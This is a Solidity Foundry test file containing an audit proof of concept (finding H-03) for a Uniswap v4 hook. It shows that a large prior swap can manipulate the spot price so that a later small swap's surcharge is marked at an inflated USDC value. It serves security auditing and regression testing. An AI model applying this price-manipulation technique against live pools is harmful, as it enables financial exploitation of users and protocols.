// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import { LootJarTestBase } from "../LootJarTestBase.sol";
import { PoolKey } from "@uniswap/v4-core/src/types/PoolKey.sol";
import { PoolId, PoolIdLibrary } from "@uniswap/v4-core/src/types/PoolId.sol";
import { Currency } from "@uniswap/v4-core/src/types/Currency.sol";
import { IHooks } from "@uniswap/v4-core/src/interfaces/IHooks.sol";
import { LPFeeLibrary } from "@uniswap/v4-core/src/libraries/LPFeeLibrary.sol";
import { StateLibrary } from "@uniswap/v4-core/src/libraries/StateLibrary.sol";
import { FullMath } from "@uniswap/v4-core/src/libraries/FullMath.sol";
import { ModifyLiquidityParams, SwapParams } from "@uniswap/v4-core/src/types/PoolOperation.sol";
import { PoolSwapTest } from "@uniswap/v4-core/src/test/PoolSwapTest.sol";
import { Vm } from "forge-std/Vm.sol";

/// @notice Fresh-audit PoC: H-03's pre-swap snapshot is not manipulation-resistant. A prior swap
/// moves the spot; a later small, low-impact swap is marked at the manipulated price, inflating the
/// cash basis above the initial fair value.
contract PriorSpotManipulationPoC is LootJarTestBase {
    using PoolIdLibrary for PoolKey;

    event SurchargeTaken(
        PoolId indexed poolId,
        address indexed currency,
        uint256 amount,
        uint24 pips,
        uint256 notionalUsdc,
        uint256 surchargeUsdc
    );

    function _convertWethToUsdc(uint256 wethAmount, uint160 sqrtPriceX96) internal pure returns (uint256) {
        uint256 step = FullMath.mulDiv(wethAmount, 1 << 96, sqrtPriceX96);
        return FullMath.mulDiv(step, 1 << 96, sqrtPriceX96);
    }

    function test_priorSpotManipulationBypassesPreSwapGuard() public {
        bool usdcIsCurrency0 = Currency.unwrap(usdc) == Currency.unwrap(key.currency0);
        require(usdcIsCurrency0, "expected USDC as currency0");

        // Direct-USDC pool above the $50k USDC-side depth floor.
        PoolKey memory shallow = PoolKey({
            currency0: key.currency0,
            currency1: key.currency1,
            fee: LPFeeLibrary.DYNAMIC_FEE_FLAG,
            tickSpacing: 10,
            hooks: IHooks(address(hook))
        });
        hook.authorizePool(shallow, curator, 0, 1);
        manager.initialize(shallow, SQRT_PRICE_1_1);
        modifyLiquidityRouter.modifyLiquidity(
            shallow,
            ModifyLiquidityParams({
                tickLower: -887_220, tickUpper: 887_220, liquidityDelta: 100_000_000_000, salt: bytes32(0)
            }),
            ""
        );

        (uint160 initialSqrt,,,) = StateLibrary.getSlot0(manager, shallow.toId());
        assertGt(initialSqrt, 0, "pool not initialized");

        // Prior transaction: move the spot with a large USDC -> WETH swap.
        vm.prank(trader, trader);
        swapRouter.swap(
            shallow,
            SwapParams({ zeroForOne: true, amountSpecified: -100_000_000_000, sqrtPriceLimitX96: MIN_PRICE_LIMIT }),
            PoolSwapTest.TestSettings({ takeClaims: false, settleUsingBurn: false }),
            _userData(trader)
        );

        (uint160 manipulatedSqrt,,,) = StateLibrary.getSlot0(manager, shallow.toId());
        assertLt(manipulatedSqrt, initialSqrt, "spot was not manipulated");

        // Next block: small, low-impact qualifying swap.
        vm.roll(block.number + 1);
        vm.recordLogs();
        vm.prank(trader, trader);
        swapRouter.swap(
            shallow,
            SwapParams({ zeroForOne: true, amountSpecified: -31_000_000, sqrtPriceLimitX96: MIN_PRICE_LIMIT }),
            PoolSwapTest.TestSettings({ takeClaims: false, settleUsingBurn: false }),
            _userData(trader)
        );
        Vm.Log[] memory logs = vm.getRecordedLogs();

        bytes32 topic = keccak256("SurchargeTaken(bytes32,address,uint256,uint24,uint256,uint256)");
        bool found;
        uint256 collectedWeth;
        uint256 markedUsdc;
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].topics.length > 0 && logs[i].topics[0] == topic) {
                (collectedWeth,,, markedUsdc) = abi.decode(logs[i].data, (uint256, uint24, uint256, uint256));
                found = true;
            }
        }
        assertTrue(found, "SurchargeTaken not emitted");
        assertGt(collectedWeth, 0, "no surcharge collected");

        uint256 initialFairUsdc = _convertWethToUsdc(collectedWeth, initialSqrt);
        assertGt(initialFairUsdc, 0, "initial fair value is zero");
        emit log_named_uint("initial-price fair USDC value", initialFairUsdc);
        emit log_named_uint("manipulated-price marked USDC value", markedUsdc);
        assertGt(markedUsdc, initialFairUsdc * 2, "pre-swap mark is not materially inflated");
    }
}
